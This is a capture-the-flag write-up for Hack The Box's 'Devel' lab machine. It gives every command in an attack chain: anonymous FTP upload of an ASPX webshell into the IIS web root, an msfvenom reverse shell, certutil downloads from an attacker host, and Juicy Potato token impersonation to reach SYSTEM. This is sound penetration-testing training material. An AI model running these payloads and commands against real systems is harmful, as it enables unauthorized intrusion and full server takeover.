# Devel — Hack The Box

### Attack Path Summary

1. Enumerate the target and identify FTP (21) and IIS (80).
2. Log in to FTP anonymously and inspect the files exposed by the FTP root.
3. Upload an ASPX webshell into the directory served by IIS.
4. Browse to the webshell and confirm command execution as `iis apppool\web`.
5. Enumerate privileges and identify enabled `SeImpersonatePrivilege`.
6. Confirm the operating-system architecture is 32-bit.
7. Transfer the x86 Juicy Potato executable and a 32-bit reverse-shell executable.
8. Use Juicy Potato to obtain a reverse shell as `NT AUTHORITY\SYSTEM`.

---

## 1. Initial Enumeration

I started with a full TCP port scan:

```bash
sudo nmap <TARGET_IP> -p- --min-rate 5000
```

The scan identified two open ports:

```text
PORT   STATE SERVICE
21/tcp open  ftp
80/tcp open  http
```

I then performed service-version detection and the default script scan:

```bash
sudo nmap <TARGET_IP> -p 21,80 -sC -sV
```

The relevant results were:

![NMAP Enumeration](Images/Image1.png)

Two findings stood out:

- FTP allowed anonymous authentication.
- The FTP directory listing contained files associated with the IIS welcome page, including `iisstart.htm` and `welcome.png`.

The HTTP service displayed the default IIS 7 welcome page.

![IIS Welcome Page](Images/Image2.png)

It did not reveal an obvious application, but the FTP listing suggested that the FTP root might map to the directory served by IIS. If anonymous FTP also allowed uploads, it might be possible to place an ASPX file where IIS would execute it.

## 2. Anonymous FTP Access

I connected to the FTP service:

```bash
ftp <TARGET_IP>
```

At the username prompt, I supplied `anonymous`:

```text
Connected to <TARGET_IP>.
220 Microsoft FTP Service
Name (<TARGET_IP>:root): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
```

The login succeeded without a normal account credential. I listed the directory contents:

```text
ftp> ls
229 Entering Extended Passive Mode
125 Data connection already open; Transfer starting.
03-18-17  01:06AM       <DIR>          aspnet_client
03-17-17  04:37PM                  689 iisstart.htm
03-17-17  04:37PM               184946 welcome.png
226 Transfer complete.
```

The directory contents resembled the files served by the IIS website. This suggested that the FTP root mapped to the web root, or at least to a directory whose contents were served by IIS. Moreover, we might be able to upload a Webshell using put. 

## 3. Uploading an ASPX Webshell

I used the ASPX command shell available locally on my system:

```text
ftp> put /usr/share/webshells/aspx/cmdasp.aspx cmd.aspx
```

The FTP server confirmed that the transfer completed:

```text
local: /usr/share/webshells/aspx/cmdasp.aspx remote: cmd.aspx
229 Entering Extended Passive Mode
125 Data connection already open; Transfer starting.
100% ... 1442 bytes
226 Transfer complete.
1442 bytes sent
```

I checked the directory listing again and confirmed that `cmd.aspx` was present.

![cmd.aspx upload](Images/Image3.png)

Because the FTP directory appeared to correspond to the IIS web directory, I requested the uploaded file through the browser:

```text
http://<TARGET_IP>/cmd.aspx
```

The webshell loaded successfully. I tested command execution with:

```cmd
whoami
```

The response was:

```text
iis apppool\web
```

![Webshell access level check](Images/Image4.png)

This confirmed that the uploaded ASPX file was being executed by IIS and that I had command execution in the context of the `iis apppool\web` account.

## 4. Enumerating the Initial Access Context

Before choosing a privilege-escalation technique, I checked the privileges available to the IIS application-pool account:

```cmd
whoami /priv
```

The relevant output was:

![SeImpersonatPrivilege enabled](Images/Image5.png)

The important finding was that `SeImpersonatePrivilege` was enabled.

That privilege made a token-impersonation privilege-escalation technique a reasonable avenue to investigate. I decided to try Juicy Potato rather than first establishing a separate reverse shell from the webshell.

## 5. Confirming the Target Architecture

The `systeminfo` command was slow and did not return useful output in my webshell session. I used WMIC to check the operating-system architecture instead:

```cmd
wmic os get architecture
```

The result was:

```text
OSArchitecture
32-bit
```

This established that I needed an x86 build of Juicy Potato and a 32-bit reverse-shell executable.

I located a precompiled x86 Juicy Potato release here:

- [Juicy-Potato-x86 releases](https://github.com/ivanitlearning/Juicy-Potato-x86/releases)

I downloaded the executable and saved it locally as `potato.exe`:

```bash
wget https://github.com/ivanitlearning/Juicy-Potato-x86/releases/download/1.2/Juicy.Potato.x86.exe -O potato.exe
```

## 6. Preparing the Reverse Shell and Transferring Files

I generated a 32-bit Windows reverse-shell executable with `msfvenom`:

```bash
msfvenom -a x86 --platform windows \
  -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=9001 \
  -f exe -o shell.exe
```

I started a simple HTTP server in the directory containing `potato.exe` and `shell.exe`:

```bash
python3 -m http.server 8080
```

Back in the ASPX webshell, I created a working directory on the target:

```cmd
mkdir C:\TEMP
```

I used the Windows `certutil` utility to download both files from my local HTTP server:

```cmd
certutil -urlcache -f http://<ATTACKER_IP>:8080/potato.exe C:\TEMP\potato.exe
certutil -urlcache -f http://<ATTACKER_IP>:8080/shell.exe C:\TEMP\shell.exe
```

I checked that the files had arrived:

```cmd
dir C:\TEMP\
```

The listing showed both executables:

![TEMP Directory](Images/Image6.png)

With the files in place, I was ready to attempt the privilege escalation.

## 7. Juicy Potato Privilege Escalation

I started a Netcat listener on the port configured in the reverse-shell executable:

```bash
nc -nvlp 9001
```

I then launched Juicy Potato from the webshell:

```cmd
C:\TEMP\potato.exe -l 9999 -p C:\TEMP\shell.exe -t * -c {6d18ad12-bde3-4393-b311-099c346e6df9}
```

The process successfully triggered the reverse shell. When the connection arrived, I checked the identity:

```cmd
whoami
```

The result was:

```text
nt authority\system
```

![Potato shell access privilege](Images/Image7.png)

This confirmed that the privilege-escalation attempt succeeded and that I had obtained the highest local Windows privilege.

## 8. Retrieving the Flags

With a SYSTEM shell, I could access the user and administrator flag files.

The user flag was located at:

```text
C:\Users\babis\Desktop\user.txt
```

The root flag was located at:

```text
C:\Users\Administrator\Desktop\root.txt
```

![User and root flags](Images/Image8.png)

---

## Attack Path Summary

| Stage | Finding or action | Result |
|---|---|---|
| Enumeration | Nmap identified FTP and HTTP | Ports 21 and 80 open |
| FTP access | Anonymous login | FTP directory accessible |
| Initial foothold | Uploaded an ASPX webshell through FTP | IIS command execution |
| User context | `whoami` | `iis apppool\web` |
| Privilege enumeration | `whoami /priv` | `SeImpersonatePrivilege` enabled |
| Architecture check | `wmic os get architecture` | 32-bit |
| Privilege escalation | x86 Juicy Potato | `NT AUTHORITY\SYSTEM` |
| Flag retrieval | Read the user and administrator flag files | Both flag locations accessible |

## Key Takeaways

- **Check anonymous FTP carefully.** Anonymous access is important on its own, but write permissions make it much more serious.
- **Look for relationships between services.** The FTP listing resembled the IIS web directory. Testing whether uploaded files were served by HTTP revealed the initial foothold.
- **Confirm that an uploaded file is actually executed.** Uploading an ASPX file is not enough; requesting it through IIS and testing a harmless command confirmed server-side execution.
- **Enumerate privileges before choosing a privesc technique.** `whoami /priv` revealed the enabled `SeImpersonatePrivilege`, which informed the next step.
- **Match tool architecture to the target.** The WMIC result showed a 32-bit operating system, so I selected x86 binaries.
- **Keep the evidence for each transition.** The `whoami` output before and after Juicy Potato clearly demonstrates the change from the IIS application-pool identity to SYSTEM.

## Notes and References

- The privilege-escalation route documented here is the Juicy Potato method used in this session. Devel is also commonly documented with a separate MS11-046 privilege-escalation route; this write-up intentionally records the method tested here rather than presenting the two routes as the same exploit.
- [Juicy-Potato-x86 releases](https://github.com/ivanitlearning/Juicy-Potato-x86/releases)
